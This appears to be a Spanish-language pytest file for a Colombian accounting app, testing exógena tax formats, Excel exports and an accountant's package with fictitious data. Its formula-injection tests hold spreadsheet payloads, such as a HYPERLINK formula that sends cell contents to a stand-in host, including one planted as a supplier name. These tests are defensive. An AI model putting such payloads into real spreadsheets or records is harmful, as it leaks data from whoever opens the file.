"""Hallazgos de la auditoría de la 1.6.0: exógena, exportes a Excel y paquete para el contador (cifras ficticias)."""
import io
from datetime import date
from decimal import Decimal

from openpyxl import load_workbook

from app import exogena, exportar
from app.models import (Banco, CategoriaGasto, CertificacionParticipacion, ContratoParticipacion, DocumentoVenta,
                        Gasto, PagoParticipacion, Tercero)

D = Decimal


def _tercero(s, nit, nombre, **kw):
    datos = dict(tipo_doc="31", dv="1", direccion="Calle 1 # 2-3", cod_municipio="11001")
    datos.update(kw)
    t = Tercero(nit=nit, nombre=nombre, **datos)
    s.add(t)
    s.flush()
    return t


def _categoria(s):
    return s.query(CategoriaGasto).filter(CategoriaGasto.cuenta.like("51%"),
                                          CategoriaGasto.concepto_exogena.isnot(None)).first()


def _venta(s, cliente, numero, fecha, base, iva, tipo="FV", referencia=None, anulada=False):
    d = DocumentoVenta(tipo=tipo, numero=numero, fecha=fecha, vencimiento=fecha, cliente=cliente, subtotal=base,
                       base_gravada=base, iva=iva, total=base + iva, referencia=referencia, anulada=anulada)
    s.add(d)
    s.flush()
    return d


def _compra(s, prov, numero, fecha, base, iva, tipo="FE", referencia=None, forma="contado"):
    g = Gasto(tipo_soporte=tipo, numero=numero, fecha=fecha, vencimiento=fecha, categoria=_categoria(s),
              proveedor=prov, subtotal=base, iva=iva, iva_descontable=True, total=base + iva, forma_pago=forma,
              cuenta_pago="110505" if forma == "contado" else None, referencia=referencia)
    s.add(g)
    s.flush()
    return g


def _fila(hoja, nit):
    filas = [f for f in hoja[1] if nit in f]
    assert len(filas) <= 1, filas
    return filas[0] if filas else None


def _escenario_nc(s):
    cli = _tercero(s, "900100200", "CLIENTE A S.A.S.", es_cliente=True)
    prov = _tercero(s, "800300400", "PROVEEDOR P S.A.S.", es_proveedor=True)
    fv = _venta(s, cli, "FV-1", date(2026, 3, 1), D("1000000"), D("190000"))
    _venta(s, cli, "NC-1", date(2026, 3, 20), D("100000"), D("19000"), tipo="NC", referencia=fv)
    g0 = _compra(s, prov, "G0", date(2025, 12, 10), D("500000"), D("95000"))
    _compra(s, prov, "NCP", date(2026, 1, 15), D("500000"), D("95000"), tipo="NC", referencia=g0)
    _compra(s, prov, "G1", date(2026, 6, 10), D("200000"), D("38000"))
    s.commit()
    return cli, prov


# ------------------------------------------------------------------ 11 y 60: IVA de devoluciones en 1005/1006

def test_exogena_iva_de_devoluciones_en_el_formato_y_tercero_correctos(s):
    _escenario_nc(s)
    hojas, _ = exogena.generar(s, 2026)
    f1005, f1006 = hojas["1005 IVA descontable"], hojas["1006 IVA generado"]
    # 1005: descontable bruto del proveedor; IVA de la NC de venta como devolución en ventas, a nombre del cliente
    assert _fila(f1005, "800300400")[-2:] == [D("38000"), 0]
    assert _fila(f1005, "900100200")[-2:] == [0, D("19000")]
    # 1006: generado bruto del cliente; IVA de la NC del proveedor como recuperado en devoluciones en compras
    assert _fila(f1006, "900100200")[-3:] == [D("190000"), 0, 0]
    assert _fila(f1006, "800300400")[-3:] == [0, D("95000"), 0]
    # ningún valor negativo en ninguna hoja
    for enc, filas in hojas.values():
        assert all(not (isinstance(v, (int, D)) and v < 0) for f in filas for v in f)


# ------------------------------------------------------------------ 12: 1001 sin negativos ni NC de otro año

def test_exogena_1001_no_resta_nc_de_facturas_de_otro_anio_ni_deja_negativos(s):
    _, prov = _escenario_nc(s)
    # NC del mismo año sobre una factura del año: sí rebaja el pago del año
    g2 = _compra(s, prov, "G2", date(2026, 7, 1), D("300000"), 0)
    _compra(s, prov, "NC2", date(2026, 7, 20), D("100000"), 0, tipo="NC", referencia=g2)
    # Proveedor con una NC sin factura asociada mayor que sus compras del año
    q = _tercero(s, "800500600", "PROVEEDOR Q S.A.S.", es_proveedor=True)
    _compra(s, q, "GQ", date(2026, 2, 1), D("50000"), 0)
    _compra(s, q, "NCQ", date(2026, 2, 10), D("80000"), 0, tipo="NC")
    s.commit()
    hojas, incompletos = exogena.generar(s, 2026)
    f1001 = hojas["1001 Pagos"]
    p = _fila(f1001, "800300400")
    assert p[13] == D("400000")  # 200.000 + 300.000 - 100.000; la NC sobre la factura de 2025 no se resta
    assert _fila(f1001, "800500600") is None  # nunca una fila negativa
    assert any("800500600" in t.nombre or "PROVEEDOR Q" in t.nombre for t, _ in incompletos)
    for enc, filas in hojas.values():
        assert all(not (isinstance(v, (int, D)) and v < 0) for f in filas for v in f)
    # en 2025 la factura G0 se reportó completa
    hojas25, _ = exogena.generar(s, 2025)
    assert _fila(hojas25["1001 Pagos"], "800300400")[13] == D("500000")


# ------------------------------------------------------------------ 13, 48 y 63: 1008 con el saldo del gestor

def test_exogena_1008_incluye_saldo_por_cobrar_al_socio_gestor(s):
    gestor = _tercero(s, "900111222", "GESTOR SAS")
    k = ContratoParticipacion(nombre="Contrato prueba", gestor=gestor)
    s.add(k)
    s.flush()
    banco = s.query(Banco).order_by(Banco.id).first()
    c = CertificacionParticipacion(contrato=k, fecha=date(2026, 10, 1), valor=D("3000000"))
    pagada = CertificacionParticipacion(contrato=k, fecha=date(2026, 5, 1), valor=D("1000000"))
    s.add_all([c, pagada])
    s.flush()
    s.add_all([PagoParticipacion(certificacion=c, fecha=date(2026, 11, 1), banco_id=banco.id, valor=D("1000000")),
               PagoParticipacion(certificacion=c, fecha=date(2027, 1, 10), banco_id=banco.id, valor=D("500000")),
               PagoParticipacion(certificacion=pagada, fecha=date(2026, 6, 1), banco_id=banco.id, valor=D("1000000"))])
    s.commit()
    hojas, _ = exogena.generar(s, 2026)
    fila = _fila(hojas["1008 Cuentas por cobrar"], "900111222")
    assert fila[0] == "1317" and fila[-1] == D("2000000")  # el pago de 2027 no rebaja el saldo al 31-12-2026


# ------------------------------------------------------------------ 14: país del cliente en el 1007

def test_exogena_1007_pais_del_cliente_del_exterior(s):
    ext = _tercero(s, "EXT12345", "FOREIGN LLC", tipo_doc="42", dv=None, pais="249",
                   cod_municipio=None, es_cliente=True)
    nal = _tercero(s, "900700800", "CLIENTE NACIONAL", cod_municipio=None, es_cliente=True)
    _venta(s, ext, "FV-10", date(2026, 4, 1), D("5000000"), 0)
    _venta(s, nal, "FV-11", date(2026, 4, 2), D("1000000"), D("190000"))
    s.commit()
    hojas, incompletos = exogena.generar(s, 2026)
    f1007 = hojas["1007 Ingresos"]
    pais = f1007[0].index("País")
    assert _fila(f1007, "EXT12345")[pais] == "249"
    assert _fila(f1007, "900700800")[pais] == "169"
    faltas = {t.nit: falta for t, falta in incompletos}
    assert "EXT12345" not in faltas  # al tercero del exterior no se le exige municipio
    assert "municipio" in faltas["900700800"]


# ------------------------------------------------------------------ 22: avisos sin tercero no enlazan a /terceros/None

def test_exogena_avisos_sin_tercero_no_enlazan_a_none(cliente_web, s):
    g = Gasto(tipo_soporte="FE", numero="SP-1", fecha=date(2026, 5, 1), categoria=_categoria(s), subtotal=D("100000"),
              iva=0, iva_descontable=False, total=D("100000"), forma_pago="contado", cuenta_pago="110505")
    s.add(g)
    s.commit()
    html = cliente_web.get("/impuestos/exogena?anio=2026").get_data(as_text=True)
    assert "sin proveedor" in html
    assert "/terceros/None" not in html


# ------------------------------------------------------------------ 15 y 55: inyección de fórmulas en Excel

def test_excel_guarda_como_texto_lo_que_parece_formula():
    textos = ['=HYPERLINK("http://ejemplo.invalid/?x="&A1,"Ver soporte")', "+57 300", "-descuento", "@SUMA(A1)",
              "\tTAB", "\rCR", "Normal"]
    wb = load_workbook(io.BytesIO(exportar.excel({"H": (["Texto", "Valor"], [[t, D("1")] for t in textos])})))
    ws = wb["H"]
    for i, t in enumerate(textos, start=2):
        c = ws.cell(row=i, column=1)
        assert c.data_type == "s" and c.value == t.replace("\r", "\n"), (t, c.data_type, c.value)  # XML normaliza \r
        if t != "Normal":
            assert c.quotePrefix
    assert ws.cell(row=2, column=2).data_type == "n"


def test_excel_de_gastos_no_activa_formula_del_nombre_del_proveedor(cliente_web, s):
    prov = _tercero(s, "800900100", '=HYPERLINK("http://ejemplo.invalid/?d="&B2,"Ver factura")', es_proveedor=True)
    _compra(s, prov, "X-1", date(2026, 3, 1), D("100000"), 0)
    s.commit()
    r = cliente_web.get("/gastos?anio=2026&xlsx=1")
    ws = load_workbook(io.BytesIO(r.data)).active
    celdas = [c for fila in ws.iter_rows(min_row=2) for c in fila if isinstance(c.value, str) and "HYPERLINK" in c.value]
    assert celdas and all(c.data_type == "s" for c in celdas)


# ------------------------------------------------------------------ 16 y 19: paquete para el contador

def test_paquete_marca_anuladas_y_corta_participacion_a_la_fecha(cliente_web, s):
    cli = _tercero(s, "900200300", "CLIENTE PAQUETE", es_cliente=True)
    _venta(s, cli, "FV-1", date(2026, 3, 1), D("10000000"), 0)
    _venta(s, cli, "FV-9", date(2026, 3, 2), D("7000000"), 0, anulada=True)
    gestor = _tercero(s, "900111333", "GESTOR PAQUETE")
    k = ContratoParticipacion(nombre="Contrato paquete", gestor=gestor)
    s.add(k)
    s.flush()
    c = CertificacionParticipacion(contrato=k, fecha=date(2026, 10, 1), valor=D("3000000"))
    s.add(c)
    s.flush()
    banco = s.query(Banco).order_by(Banco.id).first()
    s.add(PagoParticipacion(certificacion=c, fecha=date(2026, 11, 1), banco_id=banco.id, valor=D("1000000")))
    s.commit()
    r = cliente_web.get("/contabilidad/paquete?desde=2026-01-01&hasta=2026-10-31")
    assert r.status_code == 200
    wb = load_workbook(io.BytesIO(r.data))
    ws = wb["Ventas"]
    enc = [c.value for c in ws[1]]
    filas = {f[1]: dict(zip(enc, f)) for f in ws.iter_rows(min_row=2, values_only=True)}
    assert filas["FV-9"]["Estado"] == "Anulada" and filas["FV-9"]["Base"] == 0 and filas["FV-9"]["Total"] == 0
    assert filas["FV-1"]["Estado"] == "Vigente"
    assert sum(f["Base"] for f in filas.values()) == 10000000
    ws = wb["Cuentas en participación"]
    enc = [c.value for c in ws[1]]
    fila = dict(zip(enc, next(ws.iter_rows(min_row=2, values_only=True))))
    assert fila["Cobrado"] == 0 and fila["Por cobrar"] == 3000000  # el pago de noviembre es posterior al corte
